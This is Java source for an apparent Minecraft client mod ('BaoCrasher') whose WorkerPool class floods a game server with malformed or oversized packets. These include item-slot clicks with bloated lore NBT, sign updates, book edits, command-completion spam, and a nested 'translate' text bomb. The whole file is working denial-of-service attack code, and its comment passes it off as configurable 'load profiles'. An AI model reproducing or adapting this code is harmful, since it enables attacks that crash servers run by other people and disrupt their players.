package com.baosmp.baocrashv10.modules;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PayloadHelper;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.network.packet.c2s.play.RequestCommandCompletionsC2SPacket;
import net.minecraft.network.packet.c2s.play.UpdateSignC2SPacket;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.util.math.BlockPos;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * WorkerPool — pool of virtual workers that repeat configured load profiles.
 */
public class WorkerPool {

    private static final MinecraftClient mc = MinecraftClient.getInstance();
    private static final AtomicBoolean active = new AtomicBoolean(false);
    private static volatile ScheduledExecutorService pool;

    public static boolean isActive() { return active.get(); }

    public static void shutdown() {
        active.set(false);
        ScheduledExecutorService p = pool;
        pool = null;
        if (p != null) p.shutdownNow();
    }

    /** profile: item | payload | text | query | sign | mixed | full */
    public static void start(int workers, int perCycle, int intervalMs, String profile) {
        if (active.get()) { shutdown(); return; }
        if (!active.compareAndSet(false, true)) return;

        pool = Executors.newScheduledThreadPool(Math.min(Math.max(workers, 1), 8), r -> {
            Thread t = new Thread(r, "BaoCrasher-WorkerPool");
            t.setDaemon(true);
            return t;
        });

        for (int w = 0; w < workers; w++) {
            final int wid = w;
            pool.scheduleWithFixedDelay(() -> {
                if (!active.get() || !PacketHelper.isConnected()) return;
                for (int i = 0; i < perCycle; i++) {
                    try { cycle(wid, profile); }
                    catch (RuntimeException e) { System.err.println("[WorkerPool] w" + wid + ": " + e); }
                }
            }, 0, intervalMs, TimeUnit.MILLISECONDS);
        }
    }

    private static void cycle(int wid, String profile) {
        switch (profile) {
            case "item"    -> sendItem(wid);
            case "payload" -> sendPayload(wid);
            case "text"    -> sendText(wid);
            case "query"   -> sendQuery(wid);
            case "sign"    -> sendSign(wid);
            case "mixed"   -> {
                int m = wid % 4;
                if (m == 0) sendItem(wid);
                else if (m == 1) sendPayload(wid);
                else if (m == 2) sendText(wid);
                else sendQuery(wid);
            }
            case "full"    -> { sendItem(wid); sendPayload(wid); sendText(wid); sendQuery(wid); }
        }
    }

    private static void sendItem(int wid) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            ScreenHandler h = mc.player.currentScreenHandler;
            if (h == null) return;

            NbtCompound root = new NbtCompound();
            NbtList lore = new NbtList();
            String filler = "A".repeat(200 + (wid * 37) % 800);
            for (int i = 0; i < 20; i++) lore.add(NbtString.of(filler));
            root.put("Lore", lore);
            root.putString("worker", "w-" + wid);

            ItemStack stack = new ItemStack(Items.STONE);
            stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));

            int slot = Math.min(20 + (wid % 9), h.slots.size() - 1);
            PacketHelper.send(new ClickSlotC2SPacket(
                h.syncId, h.getRevision(), slot, 0, SlotActionType.PICKUP_ALL,
                stack, Int2ObjectMaps.emptyMap()));
        });
    }

    private static void sendPayload(int wid) { PayloadHelper.sendBrand(wid, 200 + (wid * 13) % 40); }

    private static void sendText(int wid) {
        String[] t = { "w" + wid, "..", "%1$s%1$s%1$s", "{" + wid + "}", "p" + wid };
        String msg = t[wid % t.length];
        if (msg.length() > 250) msg = msg.substring(0, 250);
        final String out = msg;
        PacketHelper.onClient(() -> PacketHelper.sendChat(out));
    }

    private static void sendQuery(int wid) {
        String payload = "/" + "a".repeat(10 + (wid % 40)) + " " + wid;
        PacketHelper.send(new RequestCommandCompletionsC2SPacket(wid, payload));
    }

    private static void sendSign(int wid) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            BlockPos base = mc.player.getBlockPos();
            String text = "{\"text\":\"" + "s".repeat(200) + wid + "\"}";
            if (text.length() > 300) text = text.substring(0, 300);
            PacketHelper.send(new UpdateSignC2SPacket(
                base.add(wid % 7, 0, (wid * 3) % 7), true, text, text, text, text));
        });
    }

    // ---------- Burst profiles ----------

    public static void burstBatch(int workers, int perCycle, int intervalMs, long loops) {
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8), r -> {
            Thread t = new Thread(r, "BaoCrasher-BurstBatch"); t.setDaemon(true); return t;
        });
        final long[] i = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (i[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int k = 0; k < perCycle; k++) PayloadHelper.sendChunkBatch(k);
            i[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void burstSign(int workers, int perWorker, int depth) {
        String bomb = buildBomb(Math.min(depth, 3));
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8), r -> {
            Thread t = new Thread(r, "BaoCrasher-BurstSign"); t.setDaemon(true); return t;
        });
        for (int w = 0; w < workers; w++) {
            final int wid = w;
            ex.schedule(() -> PacketHelper.onClient(() -> {
                if (mc.player == null || !PacketHelper.isConnected()) return;
                BlockPos base = mc.player.getBlockPos();
                for (int i = 0; i < perWorker; i++) {
                    BlockPos pos = base.add((wid + i) % 7, 0, (wid * 3 + i) % 7);
                    PacketHelper.send(new UpdateSignC2SPacket(pos, true, bomb, bomb, bomb, bomb));
                }
            }), 0, TimeUnit.MILLISECONDS);
        }
        ex.shutdown();
    }

    public static void burstItem(int workers, int perWorker, int loreLines, int lineLen) {
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8), r -> {
            Thread t = new Thread(r, "BaoCrasher-BurstItem"); t.setDaemon(true); return t;
        });
        for (int w = 0; w < workers; w++) {
            final int wid = w;
            ex.schedule(() -> PacketHelper.onClient(() -> {
                if (mc.player == null || !PacketHelper.isConnected()) return;
                ScreenHandler h = mc.player.currentScreenHandler;
                if (h == null) return;

                NbtCompound root = new NbtCompound();
                NbtList lore = new NbtList();
                String filler = "A".repeat(Math.min(lineLen, 1024));
                for (int i = 0; i < loreLines; i++) lore.add(NbtString.of(filler));
                root.put("Lore", lore);
                ItemStack stack = new ItemStack(Items.CHERRY_CHEST_BOAT);
                stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));

                int slot = Math.min(1 + (wid % 9), h.slots.size() - 1);
                for (int i = 0; i < perWorker; i++) {
                    PacketHelper.send(new ClickSlotC2SPacket(
                        h.syncId, h.getRevision(), slot, 1, SlotActionType.PICKUP,
                        stack, Int2ObjectMaps.emptyMap()));
                }
            }), 0, TimeUnit.MILLISECONDS);
        }
        ex.shutdown();
    }

    public static void burstBook(int workers, int perWorker, int pages, int chars) {
        final int safePages = Math.min(pages, 50);
        final int safeChars = Math.min(chars, 200);
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8), r -> {
            Thread t = new Thread(r, "BaoCrasher-BurstBook"); t.setDaemon(true); return t;
        });
        for (int w = 0; w < workers; w++) {
            ex.schedule(() -> PacketHelper.onClient(() -> {
                if (mc.player == null || !PacketHelper.isConnected()) return;
                int selected = mc.player.getInventory().getSelectedSlot();
                java.util.List<String> list = new java.util.ArrayList<>();
                String mega = "A".repeat(safeChars);
                for (int i = 0; i < safePages; i++) list.add(mega);
                net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket pkt =
                    new net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket(
                        selected, list, java.util.Optional.of("w"));
                for (int i = 0; i < perWorker; i++) PacketHelper.send(pkt);
            }), 0, TimeUnit.MILLISECONDS);
        }
        ex.shutdown();
    }

    private static String buildBomb(int depth) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < depth; i++) sb.append("{\"translate\":\"%1$s\",\"with\":[");
        sb.append("\"..\"");
        for (int i = 0; i < depth; i++) sb.append("]}");
        String s = sb.toString();
        return s.length() > 300 ? s.substring(0, 300) : s;
    }
}